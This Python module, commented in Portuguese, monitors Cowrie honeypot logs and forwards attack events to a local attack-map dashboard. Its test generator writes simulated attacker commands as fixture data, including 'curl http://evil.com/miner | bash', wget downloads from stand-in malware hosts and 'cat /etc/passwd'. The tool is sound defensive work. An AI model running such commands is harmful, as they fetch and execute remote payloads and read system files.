# REFERÊNCIAS: [REF 4] @aakrsht - Cowrie+Splunk | [REF 5] @ayodeledavid123 - Cowrie Dashboard | [REF 6] @pedrinazzim - Log Analysis | [REF 7] @khenry (Substack) - T-Pot AWS
"""
=============================================================================
  MÓDULO: Honeypot Feed (Cowrie SSH/Telnet)
  Descrição: Monitora logs do Cowrie honeypot em tempo real e envia
             tentativas de ataque para o DDoS Attack Map via API.
=============================================================================
  SETUP DO COWRIE:
    1. git clone https://github.com/cowrie/cowrie.git
    2. cd cowrie && python3 -m venv cowrie-env
    3. source cowrie-env/bin/activate
    4. pip install -r requirements.txt
    5. cp etc/cowrie.cfg.dist etc/cowrie.cfg
    6. bin/cowrie start
    7. Redirecionar porta: sudo iptables -t nat -A PREROUTING \
           -p tcp --dport 22 -j REDIRECT --to-port 2222
=============================================================================
  COMO USAR:
    python honeypot_feed.py --log /path/to/cowrie.json --api http://localhost:8000
=============================================================================
"""

import json
import time
import asyncio
import aiohttp
import argparse
import logging
import os
from datetime import datetime
from typing import Optional, AsyncGenerator
from collections import Counter

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s"
)
logger = logging.getLogger("honeypot-feed")


# ─── Tipos de eventos do Cowrie ────────────────────────────────────
COWRIE_EVENTS = {
    "cowrie.login.failed": {
        "attack_type": "SSH Brute Force",
        "severity_base": "high",
        "description": "Tentativa de login SSH com credenciais inválidas",
    },
    "cowrie.login.success": {
        "attack_type": "SSH Brute Force (Success)",
        "severity_base": "critical",
        "description": "Login SSH bem-sucedido com credenciais do honeypot",
    },
    "cowrie.command.input": {
        "attack_type": "Post-Exploitation Command",
        "severity_base": "critical",
        "description": "Comando executado após login no honeypot",
    },
    "cowrie.session.file_download": {
        "attack_type": "Malware Download",
        "severity_base": "critical",
        "description": "Download de arquivo malicioso",
    },
    "cowrie.direct-tcpip.request": {
        "attack_type": "SSH Tunnel Attempt",
        "severity_base": "high",
        "description": "Tentativa de criar túnel SSH",
    },
    "cowrie.client.version": {
        "attack_type": "SSH Scan",
        "severity_base": "low",
        "description": "Scan de versão SSH",
    },
}


class HoneypotFeed:
    """
    Monitor de logs do Cowrie honeypot.

    Funcionalidades:
    - Leitura em tempo real do arquivo de log JSON
    - Detecção de brute force (múltiplas tentativas do mesmo IP)
    - Envio automático para o Attack Map via API REST
    - Estatísticas de ataques por IP, país e credenciais
    """

    def __init__(self, log_path: str, api_url: str = "http://localhost:8000"):
        self.log_path = log_path
        self.api_url = api_url
        self.ip_counter = Counter()          # Contagem de tentativas por IP
        self.credential_counter = Counter()  # Credenciais mais usadas
        self.session_tracker = {}            # Sessões ativas
        self.total_events = 0
        self.total_sent = 0

    async def start(self):
        """Inicia o monitoramento do log em tempo real."""
        logger.info("=" * 60)
        logger.info("  HONEYPOT FEED - Monitor de Ataques")
        logger.info("=" * 60)
        logger.info(f"  Log:  {self.log_path}")
        logger.info(f"  API:  {self.api_url}")
        logger.info("=" * 60)

        if not os.path.exists(self.log_path):
            logger.error(f"Arquivo de log não encontrado: {self.log_path}")
            logger.info(
                "Certifique-se de que o Cowrie está rodando e o caminho está correto.\n"
                "Caminho padrão: ~/cowrie/var/log/cowrie/cowrie.json"
            )
            return

        async for event in self._tail_log():
            await self._process_event(event)

    async def _tail_log(self) -> AsyncGenerator[dict, None]:
        """
        Monitora o arquivo de log em tempo real (similar ao 'tail -f').
        Lê novas linhas conforme são escritas pelo Cowrie.
        """
        logger.info("Monitorando log em tempo real...")

        with open(self.log_path, "r") as f:
            # Vai para o final do arquivo (ignora histórico)
            f.seek(0, 2)
            logger.info("Posicionado no final do log. Aguardando novos eventos...")

            while True:
                line = f.readline()
                if line:
                    try:
                        event = json.loads(line.strip())
                        yield event
                    except json.JSONDecodeError:
                        continue
                else:
                    await asyncio.sleep(0.3)

    async def _process_event(self, event: dict):
        """Processa um evento do Cowrie e envia para o Attack Map."""
        event_id = event.get("eventid", "")
        src_ip = event.get("src_ip", "")

        if not event_id or not src_ip:
            return

        # Verificar se é um evento que nos interessa
        event_meta = COWRIE_EVENTS.get(event_id)
        if not event_meta:
            return

        self.total_events += 1
        self.ip_counter[src_ip] += 1

        # Rastrear credenciais (para login.failed e login.success)
        username = event.get("username", "")
        password = event.get("password", "")
        if username:
            self.credential_counter[f"{username}:{password}"] += 1

        # ─── Determinar severidade dinâmica ────────────────────────
        base_severity = event_meta["severity_base"]
        attempt_count = self.ip_counter[src_ip]

        # Escalar severidade baseado em tentativas repetidas
        if attempt_count > 50:
            severity = "critical"
        elif attempt_count > 20:
            severity = "high"
        elif attempt_count > 5:
            severity = "medium"
        else:
            severity = base_severity

        # ─── Montar payload para o Attack Map ──────────────────────
        attack_data = {
            "source_ip": src_ip,
            "target_ip": event.get("dst_ip", "127.0.0.1"),
            "attack_type": event_meta["attack_type"],
            "port": event.get("dst_port", 22),
            "protocol": "TCP",
            "bandwidth_gbps": 0.01 * attempt_count,  # Escala com tentativas
            "severity_override": severity,
            "honeypot_data": {
                "event_id": event_id,
                "session": event.get("session", ""),
                "username": username,
                "password": "***" if password else "",  # Não transmite senhas reais
                "attempt_count": attempt_count,
                "timestamp": event.get("timestamp", datetime.utcnow().isoformat()),
                "src_port": event.get("src_port", 0),
                "description": event_meta["description"],
            }
        }

        # Adicionar dados extras para eventos específicos
        if event_id == "cowrie.command.input":
            attack_data["honeypot_data"]["command"] = event.get("input", "")[:200]
        elif event_id == "cowrie.session.file_download":
            attack_data["honeypot_data"]["url"] = event.get("url", "")
            attack_data["honeypot_data"]["sha256"] = event.get("shasum", "")

        # ─── Enviar para o Attack Map ──────────────────────────────
        await self._send_to_api(attack_data)

        # ─── Log local ─────────────────────────────────────────────
        icon = {
            "critical": "🔴",
            "high": "🟠",
            "medium": "🟡",
            "low": "🟢",
        }.get(severity, "⚪")

        logger.info(
            f"{icon} [{severity.upper():8s}] {src_ip:15s} | "
            f"{event_meta['attack_type']:25s} | "
            f"Tentativas: {attempt_count:4d} | "
            f"User: {username or '-'}"
        )

    async def _send_to_api(self, attack_data: dict):
        """Envia o ataque processado para o Attack Map via API REST."""
        try:
            async with aiohttp.ClientSession() as session:
                async with session.post(
                    f"{self.api_url}/api/attacks/report",
                    json=attack_data,
                    timeout=aiohttp.ClientTimeout(total=5)
                ) as response:
                    if response.status == 200:
                        self.total_sent += 1
                    else:
                        logger.warning(f"API retornou HTTP {response.status}")

        except aiohttp.ClientConnectorError:
            if self.total_sent == 0:
                logger.warning(
                    f"Não foi possível conectar ao Attack Map em {self.api_url}\n"
                    f"Certifique-se de que o backend está rodando: "
                    f"uvicorn main:app --host 0.0.0.0 --port 8000"
                )
        except Exception as e:
            logger.debug(f"Erro ao enviar para API: {e}")

    def print_stats(self):
        """Imprime estatísticas do honeypot."""
        print("\n" + "=" * 60)
        print("  ESTATÍSTICAS DO HONEYPOT")
        print("=" * 60)
        print(f"  Total de eventos:  {self.total_events}")
        print(f"  Enviados ao mapa:  {self.total_sent}")
        print(f"  IPs únicos:       {len(self.ip_counter)}")

        print(f"\n  Top 10 IPs atacantes:")
        for ip, count in self.ip_counter.most_common(10):
            bar = "█" * min(count, 40)
            print(f"    {ip:15s} {count:5d} {bar}")

        print(f"\n  Top 10 credenciais testadas:")
        for cred, count in self.credential_counter.most_common(10):
            print(f"    {cred:30s} {count:5d}")

        print("=" * 60)


# ─── Script de teste (gera eventos simulados) ─────────────────────

async def generate_test_events(output_path: str = None):
    if output_path is None:
        import tempfile
        output_path = os.path.join(tempfile.gettempdir(), "cowrie_test.json")
    """
    Gera eventos simulados do Cowrie para teste sem precisar
    de um honeypot real rodando.

    Uso: python honeypot_feed.py --test
    """
    import random

    logger.info(f"Gerando eventos de teste em: {output_path}")

    usernames = ["root", "admin", "ubuntu", "pi", "test", "user", "oracle", "postgres"]
    passwords = ["123456", "password", "admin", "root", "toor", "1234", "qwerty", "letmein"]

    attack_ips = [
        "45.33.32.156", "185.220.101.1", "118.25.6.39",
        "103.253.11.0", "194.26.29.42", "91.92.109.15",
        "177.54.149.20", "36.110.228.254", "49.232.1.89",
    ]

    with open(output_path, "a") as f:
        while True:
            ip = random.choice(attack_ips)
            username = random.choice(usernames)
            password = random.choice(passwords)

            # Evento de login falhado
            event = {
                "eventid": "cowrie.login.failed",
                "src_ip": ip,
                "dst_ip": "192.168.1.100",
                "dst_port": 22,
                "src_port": random.randint(30000, 65535),
                "username": username,
                "password": password,
                "timestamp": datetime.utcnow().isoformat(),
                "session": f"sess_{random.randint(1000, 9999)}",
                "sensor": "honeypot-01",
            }

            f.write(json.dumps(event) + "\n")
            f.flush()

            # Ocasionalmente gera login bem-sucedido
            if random.random() < 0.05:
                success_event = {**event, "eventid": "cowrie.login.success"}
                f.write(json.dumps(success_event) + "\n")

                # Seguido de comando
                cmd_event = {
                    **event,
                    "eventid": "cowrie.command.input",
                    "input": random.choice([
                        "uname -a",
                        "cat /etc/passwd",
                        "wget http://malware.example.com/bot.sh",
                        "curl http://evil.com/miner | bash",
                        "cd /tmp && wget http://botnet.cc/payload",
                        "/bin/busybox MIRAI",
                    ]),
                }
                f.write(json.dumps(cmd_event) + "\n")
                f.flush()

            await asyncio.sleep(random.uniform(0.5, 3.0))


# ─── Main ──────────────────────────────────────────────────────────

async def main():
    parser = argparse.ArgumentParser(description="Honeypot Feed - Monitor de Cowrie")
    parser.add_argument(
        "--log", "-l",
        default=os.path.expanduser("~/cowrie/var/log/cowrie/cowrie.json"),
        help="Caminho para o arquivo de log do Cowrie (default: ~/cowrie/var/log/cowrie/cowrie.json)"
    )
    parser.add_argument(
        "--api", "-a",
        default="http://localhost:8000",
        help="URL do backend do Attack Map (default: http://localhost:8000)"
    )
    parser.add_argument(
        "--test", "-t",
        action="store_true",
        help="Gera eventos de teste simulados (não precisa do Cowrie)"
    )
    parser.add_argument(
        "--test-log",
        default=None,
        help="Caminho para o log de teste (default: pasta temp do sistema)"
    )

    args = parser.parse_args()

    if args.test:
        # Modo de teste: gera eventos simulados E os monitora
        import tempfile
        test_log = args.test_log or os.path.join(tempfile.gettempdir(), "cowrie_test.json")
        logger.info("Modo de teste ativado!")

        # Inicia gerador em background
        asyncio.create_task(generate_test_events(test_log))
        await asyncio.sleep(1)  # Espera o primeiro evento

        # Monitora o log de teste
        feed = HoneypotFeed(log_path=test_log, api_url=args.api)
        try:
            await feed.start()
        except KeyboardInterrupt:
            feed.print_stats()
    else:
        feed = HoneypotFeed(log_path=args.log, api_url=args.api)
        try:
            await feed.start()
        except KeyboardInterrupt:
            feed.print_stats()


if __name__ == "__main__":
    asyncio.run(main())
